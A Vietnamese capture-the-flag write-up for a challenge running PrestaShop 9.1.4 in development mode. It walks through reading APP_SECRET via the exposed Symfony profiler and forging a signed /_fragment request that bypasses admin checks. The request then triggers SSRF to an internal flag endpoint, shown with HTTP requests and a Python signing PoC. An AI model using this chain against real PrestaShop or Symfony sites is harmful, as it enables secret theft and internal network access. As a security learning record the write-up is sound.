# Anime Shop


## Tóm tắt exploit chain

Challenge chạy PrestaShop 9.1.4 từ source tree thay vì gói release. Điều này để lại development mode, Symfony Web Profiler và endpoint fragment hoạt động trên ứng dụng public. Chuỗi khai thác hoàn chỉnh là:

~~~text
Source-tree deployment
  -> _PS_MODE_DEV_ = true
  -> Web Profiler public
  -> đọc app/config/parameters.php
  -> lấy APP_SECRET
  -> ký request /_fragment
  -> chèn request attributes để qua hai lớp bảo vệ admin
  -> Tools::file_get_contents() SSRF vào internal:5000/admin
  -> dev exception phản chiếu response body
~~~

## Bề mặt tấn công từ source

File compose xác nhận bốn service: <code>app</code> (PrestaShop), <code>db</code>, <code>bot</code> và <code>internal</code>. Chỉ <code>app</code> được public; flag nằm tại endpoint Docker nội bộ <code>http://internal:5000/admin</code>.

~~~js
if (url.pathname === "/admin") {
  writeRaw(res, 200, process.env.FLAG || "v1t{dummy_dummy}");
}
~~~

Vì <code>internal</code> không public, hướng XSS qua report bot không đủ để đọc response do browser bị CORS chặn. Primitive cuối phải chạy server-side từ service <code>app</code>.

## 1. Xác nhận profiler không yêu cầu đăng nhập

PrestaShop mount admin dưới <code>/admin-dev</code>. Request tới trang login trả header debug token:

~~~http
GET /admin-dev/login HTTP/1.1
Host: target

HTTP/1.1 200 OK
X-Debug-Token-Link: /admin-dev/_profiler/<token>
~~~

Mở đường dẫn profiler tương ứng trả <code>200</code> khi chưa đăng nhập. Đây là bằng chứng development mode còn bật, không chỉ là suy luận từ hint.

## 2. File read qua Profiler open action

Profiler có action mở source cho developer. Path traversal bị chặn, nhưng <code>app/config/parameters.php</code> là file hợp lệ trong project nên vẫn đọc được:

~~~http
GET /admin-dev/_profiler/open?file=app/config/parameters.php&line=1 HTTP/1.1
Host: target
~~~

Response là HTML highlight source. Sau khi bỏ markup, tham số <code>secret</code> chính là Symfony <code>APP_SECRET</code>. Giá trị này không đưa vào repository; nó chỉ được dùng để tạo HMAC cho request ở bước sau.

## 3. Từ APP_SECRET tới signed fragment

Symfony chỉ cho <code>/_fragment</code> gọi controller khi query có <code>_hash</code> hợp lệ. <code>UriSigner</code> tạo chữ ký HMAC-SHA256 từ toàn bộ URI mà origin nhận được.

Điểm quan trọng là tham số <code>_path</code> được <code>parse_str()</code> rồi merge vào request attributes. Vì thế nó không chỉ chọn controller mà còn cho phép đặt các attribute ảnh hưởng đến access control:

~~~text
_controller=Tools::file_get_contents
url=http://internal:5000/admin
_anonymous_controller=1
_route=_x
~~~

Hai attribute cuối xử lý hai hàng rào riêng:

1. Firewall dùng so sánh lỏng. Chuỗi <code>"1"</code> từ <code>parse_str()</code> thỏa điều kiện <code>"1" == true</code> của <code>_anonymous_controller</code>.
2. <code>TokenizedUrlsListener</code> bỏ qua kiểm tra CSRF khi route bắt đầu bằng <code>_</code>; <code>_route=_x</code> kích hoạt nhánh này.

## 4. SSRF và kênh exfiltration

<code>Tools::file_get_contents</code> nhận attribute <code>url</code> theo tên tham số, nên controller sẽ fetch <code>http://internal:5000/admin</code> từ Docker network. Hàm trả về string, không phải Symfony Response.

Production thường chỉ trả lỗi 500 chung chung. Ở dev mode, <code>ControllerDoesNotReturnResponseException</code> hiển thị cả string mà controller trả về:

~~~text
The controller must return a Response object but it returned
a string ("v1t{...}").
~~~

Do đó trang exception vừa là dấu hiệu SSRF, vừa là kênh trả nội dung service nội bộ về client.

## 5. PoC tối giản

URI phải được ký với scheme <code>http://</code> mà origin thấy, dù client có thể kết nối qua HTTPS phía ngoài proxy.

Tệp PoC đã loại bỏ secret và cookie phiên: [anime-shop-solver.py](assets/anime-shop-solver.py).

~~~python
import base64, hashlib, hmac
from urllib.parse import quote, quote_plus, urlencode

host = "target"
path = "/admin-dev/_fragment"
secret = "<APP_SECRET đọc từ profiler>"

attrs = {
    "_controller": "Tools::file_get_contents",
    "url": "http://internal:5000/admin",
    "_anonymous_controller": "1",
    "_route": "_x",
}
query = "?_path=" + quote_plus(urlencode(attrs))
sign_base = f"http://{host}{path}{query}"
signature = base64.b64encode(
    hmac.new(secret.encode(), sign_base.encode(), hashlib.sha256).digest()
)
url = f"https://{host}{path}{query}&_hash={quote(signature)}"
print(url)
~~~

Khi request được gửi với cookie anti-bot hợp lệ, status <code>500</code> là kết quả mong đợi: body của response chứa string do service nội bộ trả về.

## Kết quả xác thực

~~~text
$ python3 solve.py
FLAG: v1t{twinky_winky_tini_tiny_duck}
~~~

## Flag

~~~text
v1t{twinky_winky_tini_tiny_duck}
~~~
